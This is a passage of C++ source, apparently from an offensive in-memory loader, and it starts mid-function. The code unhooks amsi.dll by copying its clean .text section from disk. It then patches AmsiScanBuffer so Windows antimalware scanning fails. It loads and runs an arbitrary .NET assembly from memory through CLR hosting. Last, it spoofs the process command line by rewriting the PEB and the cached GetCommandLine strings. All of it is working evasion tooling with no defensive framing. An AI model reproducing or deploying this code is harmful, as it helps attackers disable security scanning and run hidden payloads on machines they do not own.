    typedef BOOL(WINAPI* fnReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
    typedef DWORD(WINAPI* fnGetFileSize)(HANDLE, LPDWORD);
    typedef BOOL(WINAPI* fnCloseHandle)(HANDLE);
    typedef BOOL(WINAPI* fnVirtualFree)(LPVOID, SIZE_T, DWORD);

    fnCreateFileA pCreateFileA = (fnCreateFileA)pGetProcAddress(hKernel32, "CreateFileA");
    fnReadFile pReadFile = (fnReadFile)pGetProcAddress(hKernel32, "ReadFile");
    fnGetFileSize pGetFileSize = (fnGetFileSize)pGetProcAddress(hKernel32, "GetFileSize");
    fnCloseHandle pCloseHandle = (fnCloseHandle)pGetProcAddress(hKernel32, "CloseHandle");
    fnVirtualFree pVirtualFree = (fnVirtualFree)pGetProcAddress(hKernel32, "VirtualFree");

    if (!pCreateFileA || !pReadFile || !pGetFileSize || !pCloseHandle || !pVirtualFree) {
        std::cerr << "[!] Failed to resolve file I/O APIs" << std::endl;
        return false;
    }

    // Step 3: Read clean amsi.dll from disk
    HANDLE hFile = pCreateFileA("C:\\Windows\\System32\\amsi.dll",
        GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        std::cerr << "[!] Failed to open amsi.dll from disk" << std::endl;
        return false;
    }

    DWORD fileSize = pGetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE || fileSize == 0) {
        std::cerr << "[!] Failed to get amsi.dll file size" << std::endl;
        pCloseHandle(hFile);
        return false;
    }

    LPVOID diskBuffer = pVirtualAlloc(NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!diskBuffer) {
        std::cerr << "[!] Failed to allocate buffer for disk copy" << std::endl;
        pCloseHandle(hFile);
        return false;
    }

    DWORD bytesRead = 0;
    if (!pReadFile(hFile, diskBuffer, fileSize, &bytesRead, NULL) || bytesRead != fileSize) {
        std::cerr << "[!] Failed to read amsi.dll from disk" << std::endl;
        pVirtualFree(diskBuffer, 0, MEM_RELEASE);
        pCloseHandle(hFile);
        return false;
    }
    pCloseHandle(hFile);

    // Step 4: Find .text section in the on-disk copy
    PIMAGE_DOS_HEADER diskDos = (PIMAGE_DOS_HEADER)diskBuffer;
    PIMAGE_NT_HEADERS diskNt = (PIMAGE_NT_HEADERS)((UINT_PTR)diskBuffer + diskDos->e_lfanew);
    PIMAGE_SECTION_HEADER diskSections = IMAGE_FIRST_SECTION(diskNt);

    PIMAGE_SECTION_HEADER diskText = nullptr;
    for (WORD i = 0; i < diskNt->FileHeader.NumberOfSections; i++) {
        if (memcmp(diskSections[i].Name, ".text", 5) == 0) {
            diskText = &diskSections[i];
            break;
        }
    }

    if (!diskText) {
        std::cerr << "[!] Could not find .text section in disk copy" << std::endl;
        pVirtualFree(diskBuffer, 0, MEM_RELEASE);
        return false;
    }

    // Step 5: Find .text section in the in-memory copy
    PIMAGE_DOS_HEADER memDos = (PIMAGE_DOS_HEADER)hAmsi;
    PIMAGE_NT_HEADERS memNt = (PIMAGE_NT_HEADERS)((UINT_PTR)hAmsi + memDos->e_lfanew);
    PIMAGE_SECTION_HEADER memSections = IMAGE_FIRST_SECTION(memNt);

    PIMAGE_SECTION_HEADER memText = nullptr;
    for (WORD i = 0; i < memNt->FileHeader.NumberOfSections; i++) {
        if (memcmp(memSections[i].Name, ".text", 5) == 0) {
            memText = &memSections[i];
            break;
        }
    }

    if (!memText) {
        std::cerr << "[!] Could not find .text section in memory" << std::endl;
        pVirtualFree(diskBuffer, 0, MEM_RELEASE);
        return false;
    }

    // Step 6: Unhook — overwrite in-memory .text with clean disk copy
    LPVOID memTextAddr = (LPVOID)((UINT_PTR)hAmsi + memText->VirtualAddress);
    LPVOID diskTextAddr = (LPVOID)((UINT_PTR)diskBuffer + diskText->PointerToRawData);
    DWORD textSize = memText->Misc.VirtualSize;

    DWORD oldProtect = 0;
    if (!pVirtualProtect(memTextAddr, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        std::cerr << "[!] VirtualProtect failed on .text section" << std::endl;
        pVirtualFree(diskBuffer, 0, MEM_RELEASE);
        return false;
    }

    memcpy(memTextAddr, diskTextAddr, textSize);

    DWORD tmp = 0;
    pVirtualProtect(memTextAddr, textSize, oldProtect, &tmp);
    pVirtualFree(diskBuffer, 0, MEM_RELEASE);

    std::cout << "[+] AMSI .text section restored from disk (unhooked)" << std::endl;

    // Step 7: Patch AmsiScanBuffer to return E_INVALIDARG
    FARPROC pAmsiScanBuffer = pGetProcAddress(hAmsi, "AmsiScanBuffer");
    if (!pAmsiScanBuffer) {
        std::cerr << "[!] Failed to resolve AmsiScanBuffer" << std::endl;
        return false;
    }

    DWORD oldProt = 0;
#ifdef _M_X64
    // x64: mov eax, 0x80070057; ret
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
#else
    // x86: mov eax, 0x80070057; ret 0x18 (stdcall, 6 params)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC2, 0x18, 0x00 };
#endif

    if (!pVirtualProtect((LPVOID)pAmsiScanBuffer, sizeof(patch), PAGE_READWRITE, &oldProt)) {
        std::cerr << "[!] VirtualProtect failed on AmsiScanBuffer" << std::endl;
        return false;
    }

    memcpy((LPVOID)pAmsiScanBuffer, patch, sizeof(patch));

    DWORD tmp2 = 0;
    pVirtualProtect((LPVOID)pAmsiScanBuffer, sizeof(patch), oldProt, &tmp2);

    std::cout << "[+] AmsiScanBuffer patched successfully" << std::endl;
    return true;
}

bool Loader::isNetAssembly(const std::vector<BYTE>& rawDll) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)rawDll.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE)
        return false;

    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(rawDll.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE)
        return false;

    DWORD clrRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR].VirtualAddress;
    return clrRva != 0;
}

bool Loader::executeNetAssembly(const std::vector<BYTE>& assemblyBytes, const std::vector<std::string>& args)
{
    // Patch AMSI before CLR initialization
    if (!patchAmsi()) {
        std::cerr << "[!] AMSI patch failed, continuing anyway..." << std::endl;
    }

    ICLRMetaHost* pMetaHost = NULL;
    ICLRRuntimeInfo* pRuntime = NULL;
    ICorRuntimeHost* pCorHost = NULL;
    IUnknown* pUnk = NULL;

    HRESULT hr = CLRCreateInstance(CLSID_CLRMetaHost, IID_ICLRMetaHost, (LPVOID*)&pMetaHost);
    if (FAILED(hr)) {
        std::cout << "[!] CLRCreateInstance failed: 0x" << std::hex << hr << std::endl;
        return false;
    }

    hr = pMetaHost->GetRuntime(L"v4.0.30319", IID_ICLRRuntimeInfo, (LPVOID*)&pRuntime);
    if (FAILED(hr)) {
        std::cout << "[!] GetRuntime failed" << std::endl;
        pMetaHost->Release();
        return false;
    }

    hr = pRuntime->GetInterface(CLSID_CorRuntimeHost, IID_ICorRuntimeHost, (LPVOID*)&pCorHost);
    if (FAILED(hr)) {
        std::cout << "[!] GetInterface failed" << std::endl;
        pRuntime->Release();
        pMetaHost->Release();
        return false;
    }

    pCorHost->Start();

    hr = pCorHost->GetDefaultDomain(&pUnk);
    if (FAILED(hr) || !pUnk) {
        std::cout << "[!] GetDefaultDomain failed" << std::endl;
        pCorHost->Release();
        pRuntime->Release();
        pMetaHost->Release();
        return false;
    }

    IAppDomain* pAppDomain = NULL;
    hr = pUnk->QueryInterface(__uuidof(IAppDomain), (LPVOID*)&pAppDomain);
    if (FAILED(hr)) {
        std::cout << "[!] QueryInterface for AppDomain failed" << std::endl;
        pUnk->Release();
        pCorHost->Release();
        pRuntime->Release();
        pMetaHost->Release();
        return false;
    }
    std::cout << "[+] Got AppDomain" << std::endl;

    // Build SAFEARRAY from raw bytes
    SAFEARRAYBOUND bounds = { (ULONG)assemblyBytes.size(), 0 };
    SAFEARRAY* pSafeArray = SafeArrayCreate(VT_UI1, 1, &bounds);
    void* pvData = NULL;
    SafeArrayAccessData(pSafeArray, &pvData);
    memcpy(pvData, assemblyBytes.data(), assemblyBytes.size());
    SafeArrayUnaccessData(pSafeArray);

    IUnknown* pAsmUnk = NULL;
    hr = pAppDomain->Load_3(pSafeArray, &pAsmUnk);
    if (FAILED(hr) || !pAsmUnk) {
        std::cout << "[!] Load_3 failed: 0x" << std::hex << hr << std::endl;
        SafeArrayDestroy(pSafeArray);
        pAppDomain->Release();
        pUnk->Release();
        pCorHost->Release();
        pRuntime->Release();
        pMetaHost->Release();
        return false;
    }
    std::cout << "[+] Assembly loaded" << std::endl;

    IAssembly* pAssembly = NULL;
    hr = pAsmUnk->QueryInterface(__uuidof(IAssembly), (LPVOID*)&pAssembly);
    if (FAILED(hr)) {
        std::cout << "[!] QueryInterface for Assembly failed" << std::endl;
        pAsmUnk->Release();
        SafeArrayDestroy(pSafeArray);
        pAppDomain->Release();
        pUnk->Release();
        pCorHost->Release();
        pRuntime->Release();
        pMetaHost->Release();
        return false;
    }

    IUnknown* pEpUnk = NULL;
    hr = pAssembly->get_EntryPoint(&pEpUnk);
    if (FAILED(hr) || !pEpUnk) {
        std::cout << "[!] get_EntryPoint failed" << std::endl;
        pAssembly->Release();
        pAsmUnk->Release();
        SafeArrayDestroy(pSafeArray);
        pAppDomain->Release();
        pUnk->Release();
        pCorHost->Release();
        pRuntime->Release();
        pMetaHost->Release();
        return false;
    }

    IMethodInfo* pMethodInfo = NULL;
    hr = pEpUnk->QueryInterface(__uuidof(IMethodInfo), (LPVOID*)&pMethodInfo);
    if (FAILED(hr)) {
        std::cout << "[!] QueryInterface for MethodInfo failed" << std::endl;
        pEpUnk->Release();
        pAssembly->Release();
        pAsmUnk->Release();
        SafeArrayDestroy(pSafeArray);
        pAppDomain->Release();
        pUnk->Release();
        pCorHost->Release();
        pRuntime->Release();
        pMetaHost->Release();
        return false;
    }
    std::cout << "[+] Got entry point" << std::endl;

    // Build string[] args for Main
    SAFEARRAY* psaStrArgs = SafeArrayCreateVector(VT_BSTR, 0, (ULONG)args.size());
    for (LONG i = 0; i < (LONG)args.size(); i++) {
        std::wstring warg = toWideString(args[i]);
        BSTR bstr = SysAllocString(warg.c_str());
        SafeArrayPutElement(psaStrArgs, &i, bstr);
        SysFreeString(bstr);
    }

    // Wrap string[] in a VARIANT
    VARIANT vArgs;
    VariantInit(&vArgs);
    vArgs.vt = VT_ARRAY | VT_BSTR;
    vArgs.parray = psaStrArgs;

    // Wrap in outer params array (Main takes one parameter: string[])
    SAFEARRAY* psaParams = SafeArrayCreateVector(VT_VARIANT, 0, 1);
    LONG idx = 0;
    SafeArrayPutElement(psaParams, &idx, &vArgs);

    VARIANT obj, retVal;
    VariantInit(&obj);
    VariantInit(&retVal);

    std::cout << "[+] Invoking entry point with " << args.size() << " argument(s)" << std::endl;
    hr = pMethodInfo->Invoke_3(obj, psaParams, &retVal);

    if (FAILED(hr)) {
        std::cout << "[!] Invoke failed: 0x" << std::hex << hr << std::endl;
    }
    else {
        std::cout << "[+] .NET assembly execution complete" << std::endl;
    }

    // Cleanup
    SafeArrayDestroy(psaParams);
    SafeArrayDestroy(pSafeArray);
    pMethodInfo->Release();
    pEpUnk->Release();
    pAssembly->Release();
    pAsmUnk->Release();
    pAppDomain->Release();
    pUnk->Release();
    pCorHost->Stop();
    pCorHost->Release();
    pRuntime->Release();
    pMetaHost->Release();

    return SUCCEEDED(hr);
}

void Loader::spoofCommandLine(const std::vector<std::string>& args) 
{
    // Prepend a fake program name - programs expect argv[0] to be the exe path
    std::wstring cmdLine = L"program.exe";
    for (size_t i = 0; i < args.size(); i++) {
        cmdLine += L" ";
        cmdLine += toWideString(args[i]);
    }


#ifdef _M_X64
    UINT_PTR peb = __readgsqword(0x60);
    UINT_PTR processParams = *(UINT_PTR*)(peb + 0x20);
    USHORT* cmdLength = (USHORT*)(processParams + 0x70);
    USHORT* cmdMaxLength = (USHORT*)(processParams + 0x72);
    PWSTR* cmdBuffer = (PWSTR*)(processParams + 0x78);
#else
    UINT_PTR peb = __readfsdword(0x30);
    UINT_PTR processParams = *(UINT_PTR*)(peb + 0x10);
    USHORT* cmdLength = (USHORT*)(processParams + 0x40);
    USHORT* cmdMaxLength = (USHORT*)(processParams + 0x42);
    PWSTR* cmdBuffer = (PWSTR*)(processParams + 0x44);
#endif

    DWORD newLen = (DWORD)(cmdLine.length() * sizeof(wchar_t));

    // Method 1: Overwrite the existing PEB buffer in-place
    if (newLen + sizeof(wchar_t) <= *cmdMaxLength) {
        memcpy(*cmdBuffer, cmdLine.c_str(), newLen + sizeof(wchar_t));
        *cmdLength = (USHORT)newLen;
    }
    else {
        // Buffer too small, allocate new one and update PEB
        DWORD size = newLen + sizeof(wchar_t);
        wchar_t* newBuf = (wchar_t*)pVirtualAlloc(NULL, size, MEM_COMMIT, PAGE_READWRITE);
        if (newBuf) {
            memcpy(newBuf, cmdLine.c_str(), size);
            *cmdBuffer = newBuf;
            *cmdLength = (USHORT)newLen;
            *cmdMaxLength = (USHORT)size;
        }
    }

    // Method 2: Patch the cached pointer inside kernelbase.dll
    // GetCommandLineW returns a static LPWSTR, we overwrite what it points to
    LPWSTR cachedCmdLine = GetCommandLineW();
    if (cachedCmdLine) {
        DWORD oldProtect = 0;
        DWORD totalSize = (DWORD)(wcslen(cachedCmdLine) + 1) * sizeof(wchar_t);

        // Need write access since this is likely in read-only memory
        pVirtualProtect(cachedCmdLine, totalSize, PAGE_READWRITE, &oldProtect);

        if (newLen + sizeof(wchar_t) <= totalSize) {
            memcpy(cachedCmdLine, cmdLine.c_str(), newLen);
            cachedCmdLine[cmdLine.length()] = L'\0';
        }
        else {
            // Truncate if new string is longer than available space
            memcpy(cachedCmdLine, cmdLine.c_str(), totalSize - sizeof(wchar_t));
            cachedCmdLine[(totalSize / sizeof(wchar_t)) - 1] = L'\0';
        }

        pVirtualProtect(cachedCmdLine, totalSize, oldProtect, &oldProtect);
    }

    // Do the same for the ANSI version
    LPSTR cachedCmdLineA = GetCommandLineA();
    if (cachedCmdLineA) {
        DWORD oldProtect = 0;
        DWORD totalSize = (DWORD)(strlen(cachedCmdLineA) + 1);
        std::string ansiCmd(cmdLine.begin(), cmdLine.end());

        pVirtualProtect(cachedCmdLineA, totalSize, PAGE_READWRITE, &oldProtect);

        if (ansiCmd.length() + 1 <= totalSize) {
            memcpy(cachedCmdLineA, ansiCmd.c_str(), ansiCmd.length() + 1);
        }
        else {
            memcpy(cachedCmdLineA, ansiCmd.c_str(), totalSize - 1);
            cachedCmdLineA[totalSize - 1] = '\0';
        }

        pVirtualProtect(cachedCmdLineA, totalSize, oldProtect, &oldProtect);
    }

    std::cout << "[+] Command line spoofed" << std::endl;

    // Verify
    std::wcout << L"[DBG] GetCommandLineW: " << GetCommandLineW() << std::endl;
    std::cout << "[DBG] GetCommandLineA: " << GetCommandLineA() << std::endl;
}